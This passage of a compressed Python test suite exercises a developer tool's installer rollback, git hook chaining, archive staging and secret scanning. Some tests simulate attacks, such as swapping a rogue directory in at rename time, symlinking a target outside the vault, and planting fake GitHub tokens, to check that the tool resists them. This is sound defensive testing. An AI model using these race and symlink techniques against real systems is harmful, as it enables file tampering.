  try:_inst40._clear_pending_rollback_unlocked(f,_step_hook=lambda s: (_ for _ in()).throw(RuntimeError(s))if s==step_stop else None)
  except RuntimeError:y=True
  assert y;z=os.environ.get('HOME');os.environ['HOME'] =str(c)
  try:assert _inst40._peek_pending_rollback_unlocked(f)is None
  finally:
   if z is None:os.environ.pop('HOME',None)
   else:os.environ['HOME'] =z
  assert not(f/'journal.jsonl').exists()and not(f/_B4).exists()
 assert '.*.wb-stage-*/' in(REPO/'vault-template/.gitignore').read_text()and '.wb-archive-stage/' in(REPO/'vault-template/.gitignore').read_text();o=e/'tm6';o.mkdir();j=o/'unarch-lab';j.mkdir();(j/'doc.md').write_text('# Lab\n');p=c/'vault/Plans/.2026-12-27-unarch-lab.wb-stage-deadbeef';p.mkdir(parents=True);q=b'# Lab\n';_v=__import__('hashlib').sha256(q).hexdigest();(p/'doc.md').write_bytes(q);(p/_S55).write_text(json.dumps({'files': ['doc.md'],_A5: [{'path':'doc.md',_Q5:_v,'bytes':len(q),'executable':False}]}));aa=_run_t([_lbin(c,_S27),_G4],dict(b,WB_TMP_DIR=str(o),WB_DEEP_LAB_MIN_BYTES='1'));assert 'unarch-lab' in aa.stdout;_s='{"event":"selected_adapter","name":"NVIDIA RTX","backend":"Vulkan","device_type":"Cpu","device_type":"DiscreteGpu"}';_k='INFO bevy_render::renderer: AdapterInfo { name: "NVIDIA RTX", device_type: DiscreteGpu, driver: "NVIDIA", backend: Vulkan }';_t=k.extract_selected_adapter_records(_s+'\n'+_k);assert k.verify_adapter_records(_S51,_t)[0]is False;_u=k.extract_selected_adapter_records('{"event":"selected_adapter","name":broken}\n'+_k);assert k.verify_adapter_records(_S51,_u)[0]is False;slow_p=e/'slow6';_stub(slow_p,'#!/bin/sh\nsleep 30\n');ab=_t40.perf_counter();wbs_mod._run_daemon_tasks({i: (lambda:wbs_mod._run_tracked_probe([str(slow_p)],timeout=5.0))for i in range(6)},timeout_s=0.05,max_workers=6);assert(_t40.perf_counter() -ab) <0.25

def test_r41_reg(tmp_path:Path):
 b=tmp_path;import shutil as _sh41,sys as _sys,time as _t41
 for _v in(str(REPO),str(REPO/'lib')):
  if _v not in _sys.path:_sys.path.insert(0,_v)
 import wbverify as _wbv41;_m=_load_script('arch_r41',REPO/'bin'/_S14);_e=_load_script('wbr_r41',REPO/'bin'/_S66);_s=_load_script('wbs_r41',REPO/'bin'/_S27);h=REAL_GIT;i=b/'ext-shared-skills';(i/_S6).mkdir(parents=True);(i/_G2).write_text(_G7);_i= (i/_G2).lstat().st_ino;j=b/'h-sym41';(j/'.agents').mkdir(parents=True);(j/_S83).symlink_to(i);assert _run_t([str(REPO/_S5)],_ec(j)).returncode!=0;assert _run_t([str(REPO/_S5),_C9],_ec(j)).returncode!=0;assert(i/_G2).read_text() ==_G7 and(i/_G2).lstat().st_ino==_i;s=b/'h2-41';t=_ec(s);_inst_ok(t);_n=s/_S64;_sh41.rmtree(_n);assert _run_t([str(REPO/_S5)],dict(t,WB_SIMULATE_INSTALL_FAIL='mid')).returncode!=0;assert _run_t([h,_S31,_S92,str(s/_S45),_A3,_S2],t).stdout.strip() ==str(_n);_o='INFO bevy_render::renderer: AdapterInfo { name: "NVIDIA RTX", device_type: DiscreteGpu, driver: "NVIDIA", backend: Vulkan }';_t=_e.extract_selected_adapter_records('{"event":"selected_adapter","name":"llvmpipe"\n'+_o);assert _e.verify_adapter_records(_S51,_t)[0]is False;c=b/'h4a-41';a=_ec(c);_inst_ok(a);m=c/'code/p4a';_g(h,b,a,'init','-q','-b','main',str(m));assert _rc0([_lbin(c,_S7),_S20,_S30,str(m),'--global'],a);assert _run_t([h,_S31,_S92,str(c/_S45),_A3,_S2],a).returncode!=0;assert not(c/'.local/share/factorio-workbench/git-hooks/pre-push').exists();e=b/'h4b-41';g=_ec(e);l=b/'custom-gh4b';l.mkdir();_stub(l/_S3,'#!/bin/sh\necho CUSTOM_GLOBAL_4B\n');e.mkdir(parents=True,exist_ok=True);_g(h,b,g,_S31,_S92,str(e/_S45),_S2,str(l));_inst_ok(g);assert _wbv41._is_active_managed_pre_push(l/_S3);n=e/'code/p4b';_g(h,b,g,'init','-q','-b','main',str(n));assert _rc0([_lbin(e,_S7),_S20,_S30,str(n),'--global'],g);assert 'CUSTOM_GLOBAL_4B' in(l/_S3).read_text();assert _run_t([h,_S31,_S92,str(e/_S45),_A3,_S2],g).stdout.strip() ==str(l);_inst_ok(a);_stub_cdx_ok(c);b5=b/'b5-41.git';_init_bare(b5,a);f=c/'code/rc5';d=c/'code/rp5'
 for q,u in((f,'pub fn clean(){}\n'), (d,'pub fn poison(){}\n')):_g(h,b,a,'init','-q','-b','main',str(q));_setup_repo_cfg(q,b5,a);(q/_S67).write_text(u);_gac(q,a,'c1','.')
 _push_seed(f,a,'main');(f/_S67).write_text('pub fn clean2(){}\n');_gac(f,a,'c2',_S67);D='ghp_'+ ('P'*32);(d/_S67).write_text(f'// {D}\n');_gac(d,a,'p2',_S67);_c=dict(a,GIT_DIR=str(d/'.git'),GIT_WORK_TREE=str(d),GIT_COMMON_DIR=str(d/'.git'),GIT_INDEX_FILE=str(d/'.git/index'));assert _rc0([_lbin(c,_S6),_S9,_A0,_S32,'code',_S33,'g',_S30,str(f),_S35,_S1],_c);assert _rc0([h,'-C',str(f),'push',_S34,'main'],a);v=b/'h6-41';e6=_ec(v);r=b/'sc-bin41';r.mkdir();A=b/'sc-st41';A.mkdir();_stub(r/_R9,f"#!/usr/bin/env python3\nimport os, sys, pathlib\nst = pathlib.Path({str(A)!r})\nargs = [a for a in sys.argv[1:] if a != '--user']\ncmd = args[0] if args else ''\nunits = args[1:]\nif os.environ.get('FAIL_SC_ROLLBACK') == '1' and cmd in ('disable', 'stop'): sys.exit(1)\nif cmd in ('is-enabled', 'is-active'): sys.exit(0 if (st / f'{{units[0]}}.{{cmd}}').exists() else 1)\nif cmd == 'enable':\n for u in units:\n  (st / f'{{u}}.is-enabled').write_text('1')\n  if '--now' in units or '--now' in sys.argv: (st / f'{{u}}.is-active').write_text('1')\nif cmd == 'disable':\n for u in units: (st / f'{{u}}.is-enabled').unlink(missing_ok=True)\nif cmd == 'start':\n for u in units: (st / f'{{u}}.is-active').write_text('1')\nif cmd == 'stop':\n for u in units: (st / f'{{u}}.is-active').unlink(missing_ok=True)\nsys.exit(0)\n");w=dict(e6,PATH=f"{r}:{e6['PATH']}",WB_SIMULATE_CHECK_FAIL='1',FAIL_SC_ROLLBACK='1');assert _run_t([str(REPO/_S5),_N6,_S70],w).returncode!=0;x=v/_S18;assert x.is_file()and json.loads(x.read_text()).get(_P5)is True;_q=dict(e6,PATH=f"{r}:{e6['PATH']}");assert _run_t([str(REPO/_S5),_A4],_q).returncode!=0;assert not x.exists()and not(v/'.local/share/factorio-workbench/manifest.json').exists();o=b/'v7-41';(o/_N4).mkdir(parents=True);(o/'.wb-archive-stage').mkdir(mode=0o700);_l=b/'hijacked-outside41.txt';(o/'.wb-archive-stage/.gitignore').symlink_to(_l);y=b/'st7-sym';z=b/'st7-real';z.mkdir();y.symlink_to(z);(j/'.cache').symlink_to(z);s7=b/'s7-lab';s7.mkdir();(s7/'ok.md').write_text('# ok\n');_u= {k:os.environ.get(k)for k in('HOME',_S11,_S0,'TMPDIR')};os.environ.update({'HOME':str(j),_S11:str(o),_S0:str(y),'TMPDIR':str(y)})
 try:_z=_m.main([str(s7),str(o/'Plans/2026-12-27-s7')])
 finally:
  for k7,_w in _u.items():
   if _w is None:os.environ.pop(k7,None)
   else:os.environ[k7] =_w
 assert _z==2 and not _l.exists();C=b/'bg8.pid';_r=b/'spawn-bg8.sh';_stub(_r,f'#!/bin/sh\npython3 -c "import time; time.sleep(30)" </dev/null >/dev/null 2>&1 &\necho $! > {str(C)!r}\necho ok\n');aa,_x,_=_s._run_tracked_probe([str(_r)],timeout=2.0);assert aa==0 and _x.strip() =='ok';_t41.sleep(0.05);B=int(C.read_text().strip());_k=False
 try:
  os.kill(B,0);p=Path(f'/proc/{B}/stat')
  if p.exists()and ') Z ' not in p.read_text(encoding='utf-8',errors=_T5):_k=True
 except ProcessLookupError:_k=False
 assert not _k

def test_r42_reg(tmp_path:Path):
 tp=tmp_path;import shutil as _sh42,sys as _sys
 for p in(str(REPO),str(REPO/'lib')):
  if p not in _sys.path:_sys.path.insert(0,p)
 import install as _inst42,wbclean as _wbc42,wbverify as _wbv42;h=_load_script('cr_r42',REPO/'bin'/_S6);f=_load_script('wbr_r42',REPO/'bin'/_S66);b=REAL_GIT;c=tp/'ext-gh42';c.mkdir();_stub(c/_S3,'#!/bin/sh\necho EXT_HOOK_42\n');n=(c/_S3).lstat().st_ino;h1=tp/'h1-42';(h1/_S42).mkdir(parents=True);(h1/_S64).symlink_to(c);assert _run_t([str(REPO/_S5)],_ec(h1)).returncode!=0;assert(c/_S3).lstat().st_ino==n and 'EXT_HOOK_42' in(c/_S3).read_text();h2=tp/'h2-42';e2=_ec(h2);h2.mkdir(parents=True,exist_ok=True);gcfg2=h2/_S45;gcfg2.write_text('[user]\n\tname = T\n')
 def _lock_gcfg_on_check():
  gcfg2.write_text(gcfg2.read_text()+'\t# concurrent user comment\n');(h2/'.gitconfig.lock').write_text(_Q8)
 orig_chk42=_inst42.cmd_check
 def _wrapped_chk(a,quiet_fast=False):_lock_gcfg_on_check();return orig_chk42(a,quiet_fast=quiet_fast)
 _inst42.cmd_check=_wrapped_chk
 try:
  import argparse as _ap42
  with _inproc_env(e2,{_S0:str(h2/_S10),_F6:'1'}):
   w=_inst42.run_install_with_rollback(_ap42.Namespace(action=_S38,symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=True,tx_id='',read_only=False))
 finally:_inst42.cmd_check=orig_chk42
 j=h2/_S18;o=h2/_S64;assert w!=0 and j.is_file()and _wbv42._is_active_managed_pre_push(o/_S3);(h2/'.gitconfig.lock').unlink();assert _run_t([str(REPO/_S5),_A4],e2).returncode!=0;assert not j.exists()and _run_t([b,_S31,_S92,str(gcfg2),_A3,_S2],e2).returncode!=0 and 'concurrent user comment' in gcfg2.read_text();h3=tp/'h3-42';e3=_ec(h3);q=tp/'sc3-42';q.mkdir();r=tp/'st3-42';r.mkdir();s=h3/'.config/systemd/user';_stub(q/_R9,f"#!/usr/bin/env python3\nimport pathlib,sys\nst=pathlib.Path({str(r)!r});ud=pathlib.Path({str(s)!r})\nargs=[a for a in sys.argv[1:]if a not in('--user','--now')]\ncmd=args[0]if args else '';units=args[1:]\nif cmd in('enable','disable','start','stop'):\n for u in units:\n  if not(ud/u).is_file():sys.exit(1)\nif cmd in('is-enabled','is-active'):sys.exit(0 if(st/f'{{units[0]}}.{{cmd}}').exists()else 1)\nif cmd=='enable':\n for u in units:\n  (st/f'{{u}}.is-enabled').write_text('1')\n  if '--now' in sys.argv:(st/f'{{u}}.is-active').write_text('1')\nif cmd=='disable':\n for u in units:(st/f'{{u}}.is-enabled').unlink(missing_ok=True)\nif cmd=='start':\n for u in units:(st/f'{{u}}.is-active').write_text('1')\nif cmd=='stop':\n for u in units:(st/f'{{u}}.is-active').unlink(missing_ok=True)\nsys.exit(0)\n");k=dict(e3,PATH=f"{q}:{e3['PATH']}",WB_SIMULATE_CHECK_FAIL='1');assert _run_t([str(REPO/_S5),_N6,_S70],k).returncode!=0;assert not(h3/_S18).exists()and not list(r.iterdir());h4=tp/'h4-42';e4=_ec(h4);_inst_ok(e4);i=h4/'code/ra4';e=h4/'code/rb4';v=tp/'ch4';v.mkdir()
 for rx in(i,e):_g(b,tp,e4,'init','-q','-b','main',str(rx));_g(b,rx,e4,_S31,_S50,'t@e.com');_g(b,rx,e4,_S31,_S52,'T')
 (i/_H4).write_text('ok\n');(i/_S69).write_text(__import__('hashlib').sha256(b'ok\n').hexdigest()+'  ok.txt\n');_gac(i,e4,'a','.');(e/_S69).write_text(('f'*64)+'  missing.bin\n');_gac(e,e4,'b','.');_g(b,e,e4,_S31,_S37,_S2,str(v));g=dict(e4,GIT_DIR=str(e/'.git'),GIT_WORK_TREE=str(e),GIT_COMMON_DIR=str(e/'.git'));assert _rc0([_lbin(h4,_R7),_S30,str(i)],g);_g(b,i,e4,_S58,'add','-q','-b','wt-a4',str(tp/'wta4'),'main');_g(b,e,e4,_S21,'-q','-b','precious-rb4');(e/'x').write_text('1');_gac(e,e4,'x','x');_g(b,e,e4,_S21,'-q','main');_g(b,e,e4,_S21,'-q','precious-rb4');assert _rc0([_lbin(h4,_S80),f"path:{tp/'wta4'}",_H2,'--force'],g);assert _run_t([b,'-C',str(e),_S41,'--verify','precious-rb4'],e4).returncode==0;l='{"event":"selected_adapter","name":"NVIDIA RTX","device_type":"DiscreteGpu","backend":"Vulkan","selected_adapter":{"name":"llvmpipe","device_type":"Cpu","backend":"Vulkan"}}';assert f.verify_adapter_records(_S51,f.extract_selected_adapter_records(l))[0]is False;h7=tp/'h7-42';(h7/'.cargo').mkdir(parents=True);u=h7/'.cargo/config.toml';u.write_text('[net]\nretry = 2\n');called_cb7=[];_wbc42.upsert_cargo_config(h7,dry=False,on_before_mutate=lambda d,t:called_cb7.append((d.read_text(),t.read_text())));assert len(called_cb7)==1 and '[profile.dev]' not in called_cb7[0][0]and '[profile.dev]' in called_cb7[0][1];m=tp/'fifo42';os.mkfifo(m);assert _run_t([_lbin(h4,_S6),_S32,'doc',_S33,'g',_S92,str(m),_C9],e4).returncode==2


def test_fast_w4_r43_archive_exchange_both_sides(tmp_path):
 tp=tmp_path;a=_load_script('arch_r43',REPO/'bin'/_S14);v=tp/_A1;(v/_N4).mkdir(parents=True);s=tp/'s43';s.mkdir();(s/_H4).write_text('NEW\n');d=v/'Plans/d43';d.mkdir();(d/_D7).write_text(_B0);rogue=tp/'rogue43';rogue.mkdir();(rogue/_M5).write_text(_T9);st_d=tp/'st43'
 def _swap_stage_at_exch():
  sr=st_d/_A8;a=[p for p in sr.iterdir()if _E1 in p.name];assert len(a)==1;os.rename(a[0],tp/'parked43');os.rename(rogue,a[0])
 b={k:os.environ.get(k)for k in('HOME',_S11,_S0)};os.environ.update({'HOME':str(tp),_S11:str(v),_S0:str(st_d)})
 try:rc=a.main([str(s),str(d),_S75],_before_exchange_hook=_swap_stage_at_exch)
 finally:
  for k,c in b.items():
   if c is None:os.environ.pop(k,None)
   else:os.environ[k]=c
 assert rc==2 and any((p.read_text()==_B0 for p in tp.rglob(_D7)))

def test_fast_r43_install_strict_snapshot_and_systemd_bus(tmp_path):
 import sys as _sys
 for b in(str(REPO),str(REPO/'lib')):
  if b not in _sys.path:_sys.path.insert(0,b)
 import install as _inst;c=False
 try:_inst._decode_snap_json({'kind':'corrupt_unknown_kind'})
 except ValueError:c=True
 assert c;a=tmp_path/'keep_user_file.txt';a.write_text('KEEP\n');f={'managed':[(a,{'kind':'bogus_kind'})],'absent_seed_files':[],'absent_dirs':[],'systemd_timers':{}};d=False
 try:_inst.restore_managed_inventory(f)
 except ValueError:d=True
 assert d and a.read_text()=='KEEP\n';e=tmp_path/'h-bus43';eb=_ec(e);g=tmp_path/'sc-bus43';g.mkdir();_stub(g/_R9,'#!/bin/sh\necho "Failed to connect to bus: No medium found" >&2\nexit 1\n');assert _run_t([str(REPO/_S5),_N6],dict(eb,PATH=f"{g}:{eb['PATH']}")).returncode!=0;assert not(e/_S18).exists()

def test_fast_w2_r43_python_hook_main_module_pickling_and_wt_enum(tmp_path):
 c=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbverify as _wbv;f=c/'hd43';f.mkdir();g=c/'r43';g.mkdir();_stub(f/_S8,'#!/usr/bin/env python3\nimport pickle, sys\ndef top_fn(x): return x + 1\nassert pickle.loads(pickle.dumps(top_fn))(41) == 42\nsys.exit(0)\n');assert _wbv._invoke_chained_hook_preserving_basename(f/_S8,[_S34,'u'],b'',str(g),dict(os.environ))==0;d=REAL_GIT;e=_ec(c);b=c/'p1-43';a=c/'wt2-43';_g(d,c,e,'init','-q','-b','main',str(b));_g(d,b,e,_S31,_S50,'t@e.com');_g(d,b,e,_S31,_S52,'T');(b/'a').write_text('1');_gac(b,e,'init','.');_g(d,b,e,_S58,'add','-q','-b','b2',str(a),'main');(a/_S17).mkdir();_stub(a/_H9,'#!/bin/sh\necho SIBLING_TRACKED\n');_g(d,b,e,_S31,_S37,_S2,str(a/_S17));i=_wbv._list_all_worktree_roots;_wbv._list_all_worktree_roots=lambda rp,ce,fallback_top='':([fallback_top]if fallback_top else[],False)
 try:
  h=False
  try:_wbv.install_repo_pre_push_hook(b,_H0)
  except RuntimeError:h=True
  assert h and 'SIBLING_TRACKED' in(a/_H9).read_text()
 finally:_wbv._list_all_worktree_roots=i

def test_fast_w2_r43_review_gate_relevant_remotes_deadline(tmp_path:Path):
 c=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbconf as _wbc;h=_load_script('rg_r43',REPO/_F2/_D0);b=REAL_GIT;e=_ec(c);f=c/'orig43.git';_init_bare(f,e);a=c/'pr43';_g(b,c,e,'init','-q','-b','main',str(a));_setup_repo_cfg(a,f,e);(a/'a.rs').write_text('fn a(){}\n');_gac(a,e,'c1','.');_g(b,a,e,'push','-q','-u',_S34,'main');_g(b,a,e,_S21,'-q','-b','feat43','main');(a/'a.rs').write_text('fn a2(){}\n');_gac(a,e,'c2','a.rs');_g(b,a,e,'push','-q','-u',_S34,'feat43');_g(b,a,e,_B1,'add','offline-backup','/nonexistent/unreachable/backup43.git');_g(b,a,e,_S31,'remote.origin.gh-resolved','base');i=_wbc.git_common_dir(str(a));j=_run_t([b,'-C',str(a),_S41,'main'],e).stdout.strip();k=_run_t([b,'-C',str(a),_S41,'HEAD'],e).stdout.strip();l=_run_t([b,'-C',str(a),_S41,_J2],e).stdout.strip();g=os.environ.get(_S0);os.environ[_S0]=str(c/'st-rg43')
 try:
  _wbc.write_code_review_marker(i,l,target_commit_oid=k,base_oid=j,kind='code',verdict='ok',authorizes_push=True,has_blockers=False,reviewer=_A0,round_num=1);d=h.handle({'tool':_P3,'cwd':str(a),_S13:'s43',_S36:'gh pr create --title "ok" --body "ok"'});assert d is None
 finally:
  if g is None:os.environ.pop(_S0,None)
  else:os.environ[_S0]=g

def test_fast_w4_r43_preserve_dist_bind_mount_and_inode_alias(tmp_path:Path):
 tp=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbclean as _wbc;a=tp/'wt43';(a/'dist').mkdir(parents=True);(a/'.git').write_text(f"gitdir: {tp/'fakegd'}\n");b=b'ARTIFACT_43';(a/_A7).write_bytes(b);c=__import__('hashlib').sha256(b).hexdigest();d=tp/'alias-preserve43';(d/'dist').mkdir(parents=True);os.link(a/_A7,d/_A7);e={'ok':False,'unique':[{'rel_path':_A7,'src_path':str(a/_A7),_Q5:c,'is_exec':False,'bytes':len(b),_Q6:'missing-in-primary'}],'unsafe':[],'primary_repo':''};f,_,g=_wbc.preserve_dist_artifacts(a,e,d);assert not f and g;h,_,i=_wbc.preserve_dist_artifacts(a,e,tp/'mnt-preserve43',_mountinfo_text=f'99 1 259:2 /wt43/sub {tp/"mnt-preserve43"} rw - ext4 /dev/nvme0n1p2 rw\n88 1 259:2 / {tp} rw - ext4 /dev/nvme0n1p2 rw\n');assert not h and i

def test_fast_w7_r43_wb_status_git_env_isolation(tmp_path):
 a=tmp_path;g=_load_script('wbs_r43',REPO/'bin'/_S27);b=REAL_GIT;e=_ec(a);c=a/'ra43';d=a/'rb43'
 for r in(c,d):_g(b,a,e,'init','-q','-b','main',str(r));_g(b,r,e,_S31,_S50,'t@e.com');_g(b,r,e,_S31,_S52,'T');(r/'f').write_text(r.name);_gac(r,e,'c','.')
 h=_run_t([b,'-C',str(c),_S41,'HEAD'],e).stdout.strip();f=os.environ.get(_K1);os.environ[_K1]=str(d/'.git')
 try:i,j,_=g._run_line_checked(['git','-C',str(c),_S41,'HEAD'])
 finally:
  if f is None:os.environ.pop(_K1,None)
  else:os.environ[_K1]=f
 assert i==0 and j==h


def test_fast_w4_r44_archive_quarantine_unscanned_dest(tmp_path):
 tp=tmp_path;b=_load_script('arch_r44',REPO/'bin'/_S14)
 for a in('_before_exchange_hook','_at_exchange_syscall_hook'):
  sub=tp/a;v=sub/_A1;(v/_N4).mkdir(parents=True);s=sub/'s';s.mkdir();(s/_H4).write_text('NEW\n');d=v/'Plans/d';d.mkdir();(d/_D7).write_text(_B0);rogue=sub/'rogue';rogue.mkdir();(rogue/_M5).write_text(_T9);st_d=sub/'st'
  def _swap(sr=st_d/_A8,pk=sub/'parked',rg=rogue):
   a=[p for p in sr.iterdir()if _E1 in p.name];assert len(a)==1;os.rename(a[0],pk);os.rename(rg,a[0])
  c={k:os.environ.get(k)for k in('HOME',_S11,_S0)};os.environ.update({'HOME':str(sub),_S11:str(v),_S0:str(st_d)})
  try:rc=b.main([str(s),str(d),_S75],**{a:_swap})
  finally:
   for k,e in c.items():
    if e is None:os.environ.pop(k,None)
    else:os.environ[k]=e
  assert rc==2 and(d/_D7).read_text()==_B0 and(not(d/_M5).exists())and(not list(v.rglob(_M5)))

def test_fast_w4_r44_primary_dist_bind_mount_blocked(tmp_path:Path):
 tp=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbclean as _wbc;e=tp/'prim44';a=tp/'wt44';(e/'dist').mkdir(parents=True);(a/'dist').mkdir(parents=True);(a/'.git').write_text(f"gitdir: {tp/'gd44'}\n");(a/_A7).write_bytes(b'ONLY_COPY');os.link(a/_A7,e/_A7);b=_wbc.inspect_unique_dist_artifacts(a,primary_repo=e);assert not b['ok']and len(b['unique'])==1;(e/_A7).unlink();(e/_A7).write_bytes(b'ONLY_COPY');d=f'99 1 259:2 /wt44/dist {e/"dist"} rw - ext4 /dev/nvme0n1p2 rw\n88 1 259:2 / {tp} rw - ext4 /dev/nvme0n1p2 rw\n';c=_wbc.inspect_unique_dist_artifacts(a,primary_repo=e,_mountinfo_text=d);assert not c['ok']and len(c['unique'])==1

def test_fast_w2_r44_python_hook_mp_spawn(tmp_path):
 b=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbverify as _wbv;a=b/'hd44';a.mkdir();c=b/'r44';c.mkdir();_stub(a/_S3,'#!/bin/sh\n# factorio-workbench-managed-pre-push-v1\nexec /bin/true run --invoked-hook "$0" -- "$@"\n');_stub(a/_S8,'#!/usr/bin/env python3\nimport multiprocessing as mp, os, sys\ndef sq(v): return v * v\nif __name__ == "__main__":\n assert os.path.basename(sys.argv[0]) == "pre-push"\n ctx = mp.get_context("spawn")\n with ctx.Pool(1) as pool:\n  assert pool.apply(sq, (7,)) == 49\n sys.exit(0)\n');assert _wbv._invoke_chained_hook_preserving_basename(a/_S8,[_S34,'u'],b'',str(c),dict(os.environ))==0

def _fast_no_orca(h):
 (h/_S22).mkdir(parents=True,exist_ok=True)
 for a in('orca','orca-ide',_A0,'blender','nvidia-smi'):_stub(h/_S22/a,_S12)

def test_fast_r44_systemd_activation_fail_and_cargo_conc(tmp_path:Path):
 tp=tmp_path;import sys as _sys
 for sp in(str(REPO),str(REPO/'lib')):
  if sp not in _sys.path:_sys.path.insert(0,sp)
 import install as _inst;h1=tp/'h1-44';_fast_no_orca(h1);e1=_ec(h1);sc=tp/'sc44';sc.mkdir();_stub(sc/_R9,'#!/bin/sh\ncase "$*" in *enable*) exit 1;; *) exit 0;; esac\n');assert _run_t([str(REPO/_S5),_N6],dict(e1,PATH=f"{sc}:{e1['PATH']}")).returncode!=0;assert not(h1/_S47).exists();h2=tp/'h2-44';_fast_no_orca(h2);e2=_ec(h2);(h2/'.cargo').mkdir(parents=True);a=h2/'.cargo/config.toml';a.write_text('[net]\nretry = 2\n')
 def _conc_cargo(p:Path):
  if p.name=='config.toml':p.write_text('[net]\nretry = 99\n# USER_CARGO_EDIT\n')
 import argparse as _ap
 with _inproc_env(e2,{_S0:str(h2/_S10)}):
  c=_inst.run_install_with_rollback(_ap.Namespace(action=_S38,symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False),_before_replace_hook=_conc_cargo)
 assert c!=0 and 'USER_CARGO_EDIT' in a.read_text()

def test_fast_w1_r44_visual_png_validation_and_ztxt_secret(tmp_path):
 tp=tmp_path;import struct,zlib;_a=_load_script('cr_r44',REPO/'bin'/_S6)
 def _ch(t,d):
  return struct.pack('>I',len(d))+t+d+struct.pack('>I',zlib.crc32(t+d)&4294967295)
 _g=_ch(b'IHDR',struct.pack(_G9,1,1,8,2,0,0,0));_h=_ch(b'IDAT',zlib.compress(b'\x00\x11"3'));_i=_ch(b'IEND',b'');_b=tp/'trunc.png';_b.write_bytes(b'\x89PNG\r\n\x1a\n'+_g[:14]);_e=False
 try:_a.prepare_visual_attachments([],[str(_b)])
 except ValueError:_e=True
 assert _e;a='ghp_'+'Z'*34;_l=_ch(b'zTXt',b'Comment\x00\x00'+zlib.compress(f'leak={a}'.encode('ascii')));_f=tp/'zsec.png';_f.write_bytes(b'\x89PNG\r\n\x1a\n'+_g+_l+_h+_i);_c=False
 try:_a.prepare_visual_attachments([],[str(_f)])
 except _a._SecretDetectedError:_c=True
 assert _c;_d=_ch(b'tEXt',b'Author\x00Alice');_j=tp/'ok.png';_j.write_bytes(b'\x89PNG\r\n\x1a\n'+_g+_d+_h+_i);_k,_=_a.prepare_visual_attachments([],[str(_j)]);assert len(_k)==1 and b'Alice' not in _k[0][1]

def test_fast_w2_r44_review_gate_get_url_shared_deadline(tmp_path:Path):
 c=tmp_path;import time as _tm;f=_load_script('rg_r44',REPO/_F2/_D0);h=REAL_GIT;e=_ec(c);b=c/'b44.git';_init_bare(b,e);a=c/'pr44';_g(h,c,e,'init','-q','-b','main',str(a));_setup_repo_cfg(a,b,e);(a/'a').write_text('1');_gac(a,e,'c1','.');_g(h,a,e,'push','-q','-u',_S34,'main');_g(h,a,e,_S21,'-q','-b','feat44','main');(a/'a').write_text('2');_gac(a,e,'c2','a');_g(h,a,e,'push','-q','-u',_S34,'feat44')
 for i in range(4):_g(h,a,e,_B1,'add',f'f{i}',str(b));_g(h,a,e,_S31,f'remote.f{i}.gh-resolved',f'u/r{i}')
 _g(h,a,e,_S31,'remote.origin.gh-resolved','base');f._PR_GATE_BUDGET_S=0.25;j=c/'sgit';j.mkdir();_stub(j/'git',f'#!/bin/sh\ncase "$*" in *"symbolic-ref"*|*"config"*|*"remote get-url"*) sleep 0.12;; esac\nexec {h!r} "$@"\n');k=os.environ.get('PATH');os.environ['PATH']=f"{j}:{k}";g=_tm.monotonic()
 try:d=f.handle({'tool':_P3,'cwd':str(a),_S13:'s44',_S36:'gh pr create --title "t" --body "b"'})
 finally:os.environ['PATH']=k or ''
 assert d is not None and d.get('decision')=='deny' and(_tm.monotonic()-g)<0.85

def test_fast_w4_r45_archive_exchange_all_three_cases(tmp_path:Path):
 tp=tmp_path;am=_load_script('arch_r45',REPO/'bin'/_S14)
 for mode in('both_mismatch','rev_fail','inplace_mut'):
  sub=tp/mode;v=sub/_A1;(v/_N4).mkdir(parents=True);s=sub/'s';s.mkdir();(s/_H4).write_text('NEW\n');d=v/'Plans/d';d.mkdir();(d/_D7).write_text(_B0);rg1=sub/'rg1';rg1.mkdir();(rg1/_M5).write_text('EVIL1\n');rg2=sub/'rg2';rg2.mkdir();(rg2/'evil2.txt').write_text('EVIL2\n');st=sub/'st';orig_ex=am._linux_rename_exchange;calls=[0]
  def _ex_wrap(*a,_m=mode,_ox=orig_ex,_c=calls,**kw):
   _c[0]+=1
   if _m=='rev_fail' and _c[0]>=2:return(False,5)
   return _ox(*a,**kw)
  def _hook(_m=mode,sr=st/_A8,dd=d,r1=rg1,r2=rg2,pk=sub/'pk',pk2=sub/'pk2'):
   a=[p for p in sr.iterdir()if _E1 in p.name];assert len(a)==1
   if _m=='inplace_mut':(a[0]/_H4).write_text('MUTATED_AT_SYSCALL\n');(a[0]/'sneak.txt').write_text(_T9)
   elif _m=='rev_fail':os.rename(a[0],pk);os.rename(r1,a[0])
   else:os.rename(a[0],pk);os.rename(r1,a[0]);os.rename(dd,pk2);os.rename(r2,dd)
  b={k:os.environ.get(k)for k in('HOME',_S11,_S0)};os.environ.update({'HOME':str(sub),_S11:str(v),_S0:str(st)});am._linux_rename_exchange=_ex_wrap
  try:rc=am.main([str(s),str(d),_S75],_at_exchange_syscall_hook=_hook)
  finally:
   am._linux_rename_exchange=orig_ex
   for k,c in b.items():
    if c is None:os.environ.pop(k,None)
    else:os.environ[k]=c
  assert rc==2 and not list(v.rglob('evil*.txt'))and not list(v.rglob('sneak.txt'))and any(p.read_text()==_B0 for p in sub.rglob(_D7))

def test_r45_install_unmanaged_dir_and_systemd_states(tmp_path:Path):
 b=tmp_path;import sys as _sys
 for e in(str(REPO),str(REPO/'lib')):
  if e not in _sys.path:_sys.path.insert(0,e)
 import install as _inst;c=b/'h1';_fast_no_orca(c);i=_ec(c);a=c/_S68;a.mkdir(parents=True);(a/_S53).write_text('# old\n');(a/'custom_user.md').write_text('KEEP_ME\n');assert _run_t([str(REPO/_S5)],i).returncode!=0;assert(a/'custom_user.md').read_text()=='KEEP_ME\n';j=b/'h2';k=_ec(j);d=b/'emptyb';d.mkdir()
 for f in(_E8,'git','sh'):
  g=__import__('shutil').which(f)
  if g:(d/f).symlink_to(g)
